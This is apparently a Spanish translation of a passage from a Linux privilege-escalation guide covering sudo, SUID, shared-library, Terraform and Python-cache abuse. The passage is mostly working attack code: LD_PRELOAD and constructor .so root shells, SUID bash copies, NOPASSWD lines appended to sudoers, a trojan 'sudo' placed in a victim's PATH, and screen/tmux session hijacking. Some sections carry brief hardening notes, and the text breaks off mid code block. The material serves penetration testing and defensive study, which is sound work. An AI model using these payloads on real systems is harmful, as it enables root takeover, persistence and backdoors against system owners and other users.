Si puedes inspeccionar el script privilegiado, identifica los módulos importados y su ruta de caché:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Flujo de explotación:

1. Ejecuta una vez el script permitido por sudo para que Python cree el archivo de caché legítimo, si aún no existe.
2. Lee los primeros 16 bytes del archivo `.pyc` legítimo y reutilízalos en el archivo envenenado.
3. Compila un objeto de código con la carga útil, aplica `marshal.dumps(...)`, elimina el archivo de caché original y vuelve a crearlo con la cabecera original seguida de tu código de bytes malicioso.
4. Vuelve a ejecutar el script permitido por sudo para que la importación ejecute tu carga útil como root.

Notas importantes:

- Reutilizar el encabezado original es clave porque Python compara los metadatos de la caché con el archivo fuente, no comprueba si el cuerpo del bytecode coincide realmente con el código fuente.
- Esto resulta especialmente útil cuando el archivo fuente pertenece a root y no se puede modificar, pero sí se puede escribir en el directorio `__pycache__` que lo contiene.
- `PYTHONDONTWRITEBYTECODE=1` y `python -B` impiden que Python escriba archivos `.pyc` nuevos; **no** impiden que cargue una caché ya válida que haya reemplazado un atacante. El límite crucial es si un usuario con menos privilegios puede reemplazar una caché que la importación privilegiada vaya a aceptar. Python comprueba los metadatos de fecha y tamaño, o de hash, antes de cargar el bytecode almacenado en caché. Consulta la [referencia de importación de Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) y la [documentación de la línea de comandos](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Estructura mínima de la prueba de concepto:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Asegúrate de que ningún directorio de la ruta de importación de Python con privilegios elevados sea modificable por usuarios con pocos privilegios, incluido `__pycache__`.
- Audita la propiedad y los permisos de los directorios de caché, incluidos los archivos `.pyc` existentes. Desactivar la escritura de bytecode puede reducir la creación de cachés nuevas, pero no neutraliza una caché existente que se pueda reemplazar.
- Trata los módulos locales de Python y los directorios de caché modificables igual que tratarías los scripts de shell o las bibliotecas compartidas modificables que ejecuta root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV conservado mediante sudo env_keep → shell de root

Si sudoers conserva `BASH_ENV` (p. ej., `Defaults env_keep+="ENV BASH_ENV"`), puedes aprovechar el comportamiento de inicio no interactivo de Bash para ejecutar código arbitrario como root al invocar un comando permitido.<sup>[[24]](#references)</sup>

- Por qué funciona: en los shells no interactivos, Bash evalúa `$BASH_ENV` y carga ese archivo antes de ejecutar el script de destino. Muchas reglas de sudo permiten ejecutar un script o un envoltorio de shell. Si sudo conserva `BASH_ENV`, tu archivo se carga con privilegios de root.<sup>[[23]](#references)</sup>

- Requirements:
  - Una regla de sudo que puedas ejecutar (cualquier destino que invoque `/bin/bash` de forma no interactiva, o cualquier script de Bash).
  - `BASH_ENV` presente en `env_keep` (compruébalo con `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Quita `BASH_ENV` (y `ENV`) de `env_keep`; es preferible usar `env_reset`.
  - Evita los envoltorios de shell para los comandos permitidos por sudo; usa binarios mínimos.
  - Considera habilitar el registro de E/S de sudo y las alertas cuando se usen variables de entorno conservadas.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform mediante sudo con HOME conservado (!env_reset)

Cuando sudo permite ejecutar Terraform como un usuario con más privilegios, `!env_reset` es un indicio para comprobar qué variables de entorno se conservan realmente con esa regla en particular. Confirma el valor efectivo de `HOME` o `TF_CLI_CONFIG_FILE` antes de considerar que un archivo `.terraformrc` o `terraform.rc` modificable por quien invoca el comando sea la configuración activa de la CLI. Una entrada `provider_installation.dev_overrides` solo es relevante si el comando de Terraform establecido carga ese proveedor y quien invoca el comando puede colocar su ejecutable en el directorio seleccionado.<sup>[[25]](#references)</sup>

- Apunta el proveedor requerido a un directorio en el que se pueda escribir y coloca un complemento malicioso con el nombre del proveedor (p. ej., `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform no supera el protocolo de enlace del complemento de Go, pero ejecuta la carga útil como root antes de cerrarse y deja una shell SUID.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Anulación de TF_VAR + omisión de la validación de enlaces simbólicos

Se pueden proporcionar variables de Terraform mediante variables de entorno `TF_VAR_<name>` si la regla de sudo específica las conserva. Una **lectura** mediante un enlace simbólico de origen también requiere un proveedor que siga el enlace y copie el resultado protegido en un destino legible por quien lo invoca. Una **escritura** mediante un enlace simbólico de destino requiere, por separado, una entrada de destino controlada por quien lo invoca y un proveedor con privilegios que siga el enlace al escribir; un trabajo programado posterior es solo una posible consecuencia. Antes de probar cualquiera de las dos vías, inspecciona la autorización exacta de sudo, los archivos `.tf` pertinentes, la configuración de CLI seleccionada y la propiedad de las rutas mediante comandos de solo lectura como `sudo -l`, `stat` y `readlink`. Las validaciones léxicas débiles como `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` no resuelven enlaces simbólicos:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform resuelve el enlace simbólico y copia el `/root/root.txt` real en un destino legible por un atacante. El mismo método puede utilizarse para **escribir** en rutas privilegiadas creando previamente enlaces simbólicos de destino (p. ej., apuntando la ruta de destino del proveedor a una ubicación dentro de `/etc/cron.d/`).

### requiretty / !requiretty

En algunas distribuciones antiguas, sudo puede configurarse con `requiretty`, que obliga a ejecutar sudo únicamente desde un TTY interactivo. Si se establece `!requiretty` (o la opción está ausente), sudo puede ejecutarse desde contextos no interactivos, como shells inversas, trabajos cron o scripts.

```bash
Defaults !requiretty
```

Esto no constituye por sí solo una vulnerabilidad directa, pero amplía las situaciones en las que se pueden abusar las reglas de sudo sin necesitar un PTY completo.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / secure_path inseguro → secuestro de PATH

Si `sudo -l` muestra `env_keep+=PATH` o una `secure_path` que contiene entradas en las que puede escribir un atacante (p. ej., `/home/<user>/bin`), un comando externo sin ruta explícita dentro del objetivo permitido por sudo puede quedar suplantado.<sup>[[3]](#references)</sup> También conviene revisar la ausencia de una `secure_path` efectiva **si** el entorno de sudo del comando conserva una `PATH` controlada por quien lo invoca; su ausencia por sí sola no demuestra que así sea. Lee el script permitido sin ejecutarlo y, luego, verifica la regla exacta de RunAs y argumentos, la ruta de búsqueda efectiva de comandos y la existencia de un directorio anterior que permita escritura y recorrido y que contenga el nombre del comando. La autenticación, `NOEXEC`, los comandos internos del shell y las rutas absolutas de comandos pueden cambiar el resultado.

- Requisitos: una regla de sudo (a menudo `NOPASSWD`) que ejecute un script o binario que invoque comandos sin rutas absolutas (`free`, `df`, `ps`, etc.) y una entrada de PATH escribible que se busque primero.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Ejecución de sudo que omite las rutas
**Salta** para leer otros archivos o usar **enlaces simbólicos**. Por ejemplo, en el archivo sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Si se utiliza un **comodín** (\*), es aún más fácil:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Medidas de mitigación**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Comando de sudo/binario SUID sin ruta de comando

Si se concede el **permiso sudo** para un solo comando **sin especificar la ruta**: _hacker10 ALL= (root) less_ , puedes aprovecharlo cambiando la variable PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Esta técnica también puede usarse si un binario **suid** **ejecuta otro comando sin especificar su ruta (comprueba siempre con** _**strings**_ **el contenido de un binario SUID sospechoso)**.

[Ejemplos de cargas útiles para ejecutar.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Binario SUID con ruta del comando

Si el binario **suid** **ejecuta otro comando especificando su ruta**, puedes intentar **exportar una función** cuyo nombre sea el del comando que invoca el archivo suid.

Por ejemplo, si un binario suid invoca _**/usr/sbin/service apache2 start**_ , debes intentar crear la función y exportarla:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Entonces, al invocar el binario suid, se ejecutará esta función

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Envoltorios SUID personalizados para cp

Una utilidad SUID propiedad de root que acepta rutas de origen y destino puede atravesar dos límites de confianza diferentes. Si construye un comando de shell a partir de cualquiera de los argumentos (por ejemplo, pasando un comando `cp` construido a `system()`), los metacaracteres del shell podrían ejecutar otro comando con sus privilegios efectivos. Aunque invoque `cp` de forma segura, sin usar un shell, un destino sin restricciones puede permitir escrituras arbitrarias con privilegios en archivos como `/etc/passwd`. Revisa cómo gestiona los argumentos el envoltorio, el comportamiento del UID efectivo, las restricciones del destino y si el archivo copiado conserva contenido controlado por quien lo invoca; un error genérico de `cp` o el bit SUID por sí solos no prueban ninguna de las dos posibilidades. Enumera el binario y sus permisos de forma pasiva antes de realizar cualquier prueba manual.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Script modificable ejecutado por un envoltorio SUID

Un error de configuración habitual en aplicaciones personalizadas es un envoltorio binario SUID propiedad de root que ejecuta un script modificable por usuarios con pocos privilegios.

Patrón típico:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Si se puede modificar `/usr/local/bin/backup.sh`, puedes añadir comandos de carga útil y luego ejecutar el envoltorio SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Comprobaciones rápidas:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Esta vía de ataque es especialmente común en los envoltorios de «mantenimiento» o «copias de seguridad» que se encuentran en `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD y **LD_LIBRARY_PATH**

La variable de entorno **LD_PRELOAD** se utiliza para especificar una o varias bibliotecas compartidas (archivos .so) que el cargador debe cargar antes que todas las demás, incluida la biblioteca estándar de C (`libc.so`). Este proceso se conoce como precarga de una biblioteca.

Sin embargo, para mantener la seguridad del sistema y evitar que se aproveche esta función, especialmente con ejecutables **suid/sgid** , el sistema aplica ciertas condiciones:

- El cargador ignora **LD_PRELOAD** en los ejecutables cuyo ID de usuario real (_ruid_) no coincide con el ID de usuario efectivo (_euid_).
- En los ejecutables con suid/sgid, solo se precargan las bibliotecas ubicadas en rutas estándar que también tengan suid/sgid.

La escalada de privilegios puede ocurrir si puedes ejecutar comandos con `sudo` y la salida de `sudo -l` incluye la declaración **env_keep+=LD_PRELOAD**. Esta configuración permite que la variable de entorno **LD_PRELOAD** persista y se reconozca incluso cuando se ejecutan comandos con `sudo`, lo que puede llevar a la ejecución de código arbitrario con privilegios elevados.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Guardar como **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

A continuación, **compílalo** usando:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Por último, **eleva los privilegios** ejecutando

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Se puede abusar de una escalada de privilegios similar si el atacante controla la variable de entorno **LD_LIBRARY_PATH** , ya que controla la ruta donde se buscarán las bibliotecas.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Binario SUID: inyección de .so

Si encuentras un binario con permisos **SUID** que parezca inusual, es recomendable comprobar si carga correctamente los archivos **.so** . Puedes comprobarlo ejecutando el siguiente comando:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Por ejemplo, encontrar un error como _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ sugiere que podría ser explotable.

Para explotarlo, se puede crear un archivo C, por ejemplo _"/path/to/.config/libcalc.c"_, que contenga el siguiente código:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Una vez compilado y ejecutado, este código intenta elevar los privilegios manipulando los permisos de los archivos y ejecutando un shell con privilegios elevados.

Compila el archivo C anterior como un archivo de objeto compartido (.so) con:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Por último, al ejecutar el binario SUID afectado debería activarse el exploit, lo que podría comprometer el sistema.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Secuestro de objetos compartidos

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Ahora que hemos encontrado un binario SUID que carga una biblioteca desde una carpeta en la que podemos escribir, creemos la biblioteca en esa carpeta con el nombre necesario:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Si aparece un error como

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

significa que la biblioteca que has generado debe tener una función llamada `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) es una lista seleccionada de binarios de Unix que un atacante puede explotar para eludir las restricciones de seguridad locales. [**GTFOArgs**](https://gtfoargs.github.io/) es lo mismo, pero para los casos en los que **solo puedes inyectar argumentos** en un comando.

El proyecto recopila funciones legítimas de binarios de Unix de las que se puede abusar para escapar de shells restringidos, escalar o mantener privilegios elevados, transferir archivos, iniciar shells de enlace y reversas, y facilitar otras tareas posteriores a la explotación.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Si puedes acceder a `sudo -l`, puedes usar la herramienta [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) para comprobar si encuentra cómo explotar alguna regla de sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Reutilización de tokens de sudo

En los casos en que tienes **acceso a sudo** pero no la contraseña, puedes escalar privilegios **esperando a que se ejecute un comando sudo y secuestrando luego el token de sesión**.<sup>[[18]](#references)</sup>

Requisitos para escalar privilegios:

- Ya tienes una shell como usuario «_sampleuser_»
- «_sampleuser_» ha **usado `sudo`** para ejecutar algo en los **últimos 15 minutos** (por defecto, esa es la duración del token de sudo que nos permite usar `sudo` sin introducir ninguna contraseña)
- `cat /proc/sys/kernel/yama/ptrace_scope` es 0
- `gdb` está disponible (puedes subirlo)

(Puedes habilitar temporalmente `ptrace_scope` con `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` o modificar permanentemente `/etc/sysctl.d/10-ptrace.conf` y establecer `kernel.yama.ptrace_scope = 0`)

Si se cumplen todos estos requisitos, **puedes escalar privilegios usando:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- El **primer exploit** (`exploit.sh`) creará el binario `activate_sudo_token` en _/tmp_. Puedes usarlo para **activar el token de sudo en tu sesión** (no obtendrás automáticamente una shell de root; ejecuta `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- El **segundo exploit** (`exploit_v2.sh`) creará una shell sh en _/tmp_ **propiedad de root y con setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- El **tercer exploit** (`exploit_v3.sh`) **creará un archivo sudoers** que hace que los **tokens de sudo sean permanentes y permite que todos los usuarios utilicen sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Nombre de usuario>

Si tienes **permisos de escritura** en la carpeta o en cualquiera de los archivos creados dentro de ella, puedes usar el binario [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) para **crear un token de sudo para un usuario y un PID**.\
Por ejemplo, si puedes sobrescribir el archivo _/var/run/sudo/ts/sampleuser_ y tienes una shell como ese usuario con el PID 1234, puedes **obtener privilegios de sudo** sin necesidad de conocer la contraseña, haciendo lo siguiente:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

El archivo `/etc/sudoers` y los archivos de `/etc/sudoers.d` configuran quién puede usar `sudo` y cómo. Estos archivos, **por defecto, solo pueden ser leídos por el usuario root y el grupo root**.\
**Si** puedes **leer** este archivo, podrías **obtener información interesante**, y si puedes **escribir** en cualquier archivo, podrás **escalar privilegios**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Si puedes escribir, puedes aprovechar este permiso

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Otra forma de aprovechar estos permisos:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Hay algunas alternativas al binario `sudo`, como `doas` para OpenBSD; recuerda revisar su configuración en `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Si `doas` permite usar un editor o intérprete, comprueba los escapes al estilo GTFOBins:

```bash
doas vim
:!/bin/sh
```

Una regla de `doas` con privilegios de root para el `dstat` original basado en Python también justifica revisar la ruta de los complementos. Su [manual](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) y su [código fuente](https://github.com/dstat-real/dstat/blob/master/dstat) enumeran `/usr/share/dstat/` y `/usr/local/share/dstat/` entre las ubicaciones de los complementos `dstat_*.py`. Si el usuario actual puede escribir y buscar en una ubicación que use realmente la versión instalada, un complemento seleccionado puede ejecutarse con la identidad RunAs de `doas`. Confirma la regla efectiva, la búsqueda de complementos en esa versión, los permisos o las ACL del directorio y sus directorios superiores, y si quien invoca el programa puede seleccionar un complemento; una regla de `dstat` o un directorio modificable por sí solos son solo indicios. Otras implementaciones de `dstat` pueden usar sistemas de complementos diferentes. Inspecciona los metadatos de forma pasiva, sin cargar ningún complemento.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Secuestro de sudo

Si sabes que un **usuario suele conectarse a una máquina y usa `sudo`** para escalar privilegios y has obtenido una shell en el contexto de ese usuario, puedes **crear un nuevo ejecutable de sudo** que ejecute tu código como root y luego el comando del usuario. Después, **modifica el $PATH** del contexto del usuario (por ejemplo, añadiendo la nueva ruta en .bash_profile) para que, cuando el usuario ejecute sudo, se ejecute tu ejecutable de sudo.

Ten en cuenta que, si el usuario usa un shell distinto (no bash), tendrás que modificar otros archivos para añadir la nueva ruta. Por ejemplo, [ sudo-piggyback](https://github.com/APTy/sudo-piggyback) modifica `~/.bashrc`, `~/.zshrc` y `~/.bash_profile`. Puedes encontrar otro ejemplo en [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

O ejecutar algo como:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Biblioteca compartida

### ld.so

El archivo `/etc/ld.so.conf` indica **de dónde proceden los archivos de configuración cargados**. Normalmente, este archivo contiene la siguiente ruta: `include /etc/ld.so.conf.d/*.conf`

Eso significa que se leerán los archivos de configuración de `/etc/ld.so.conf.d/*.conf`. Estos archivos de configuración **apuntan a otras carpetas** en las que se **buscarán** **bibliotecas** . Por ejemplo, el contenido de `/etc/ld.so.conf.d/libc.conf` es `/usr/local/lib`. **Esto significa que el sistema buscará bibliotecas en `/usr/local/lib`**.

Si, por alguna razón, **un usuario tiene permisos de escritura** en cualquiera de las rutas indicadas: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, cualquier archivo dentro de `/etc/ld.so.conf.d/` o cualquier carpeta indicada en el archivo de configuración dentro de `/etc/ld.so.conf.d/*.conf`, podría escalar privilegios.\
Echa un vistazo a **cómo explotar esta configuración incorrecta** en la siguiente página:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Al copiar la biblioteca en `/var/tmp/flag15/`, el programa la utilizará desde esa ubicación, tal como especifica la variable `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Después, crea una biblioteca maliciosa en `/var/tmp` con `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Capacidades

Las capacidades de Linux proporcionan a un proceso un **subconjunto de los privilegios de root disponibles**. Esto divide eficazmente los **privilegios de root en unidades más pequeñas y diferenciadas**. Luego, cada una de estas unidades se puede conceder de forma independiente a los procesos. De esta manera, se reduce el conjunto total de privilegios y disminuyen los riesgos de explotación.\
Lee la siguiente página para **obtener más información sobre las capacidades y cómo abusar de ellas**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Permisos de directorios

En un directorio, el **bit de «ejecución»** implica que el usuario afectado puede «**cd**» en la carpeta.\
El bit de **«lectura»** implica que el usuario puede **listar** los **archivos**, y el bit de **«escritura»** implica que el usuario puede **eliminar** y **crear** nuevos **archivos**.

## <span class="translation-source-anchor" id="acls"></span>ACL

Las listas de control de acceso (ACL) representan una capa secundaria de permisos discrecionales que puede **anular los permisos tradicionales ugo/rwx**. Estos permisos mejoran el control del acceso a archivos o directorios, ya que permiten conceder o denegar derechos a usuarios específicos que no son propietarios ni miembros del grupo. Este nivel de **granularidad permite una gestión del acceso más precisa**. Puedes encontrar más detalles [**aquí**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Concede** al usuario «kali» permisos de lectura y escritura sobre un archivo:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Obtén** los archivos del sistema que tienen ACL específicas:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Puerta trasera oculta mediante ACL en archivos de inclusión de sudoers

Una configuración incorrecta habitual es un archivo propiedad de root en `/etc/sudoers.d/` con modo `440` que, aun así, concede acceso de escritura a un usuario con pocos privilegios mediante una ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Si ves algo como `user:alice:rw-`, el usuario puede añadir una regla de sudo a pesar de los bits de modo restrictivos:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Esta vía de persistencia/escalada de privilegios mediante ACL tiene un gran impacto porque es fácil pasarla por alto en revisiones que solo usan `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Sesiones de shell abiertas

El acceso a GNU Screen entre usuarios depende de la **configuración y la ACL de la sesión en ejecución**, no solo de la versión. [La documentación de GNU Screen indica](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) que debe compilarse con compatibilidad multiusuario; `multiuser on` y una concesión `acladd` o una concesión adecuada de `aclchg` permiten que otro usuario se conecte. [El manual también exige que sea setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) para buscar sesiones de otros usuarios. La presencia de un socket visible propiedad de root o de un binario `screen` con SUID no demuestra por sí sola que haya una shell de root a la que se pueda conectar. Antes de considerarlo una escalada, confirma que la sesión activa sea multiusuario, que el usuario actual tenga permisos efectivos para introducir comandos y que la shell de esa sesión se ejecute como el propietario con privilegios.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>secuestro de sesiones de screen

**Listar sesiones de screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![secuestro de sesiones de screen - Ubicaciones de los sockets (algunos sistemas exponen uno como enlace simbólico del otro): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Conectarse a una sesión**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>secuestro de sesiones de tmux

Esto era un problema en las **versiones antiguas de tmux**. No pude secuestrar una sesión de tmux (v2.1) creada por root como usuario sin privilegios.

**Listar sesiones de tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Ubicaciones de los sockets (algunos sistemas exponen uno como enlace simbólico del otro) - secuestro de sesiones de tmux: tmux -S /tmp/dev sess ls Listar usando ese socket; puedes iniciar una sesión de tmux en ese socket...](<../../images/image (837).png>)

**Conectarse a una sesión**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
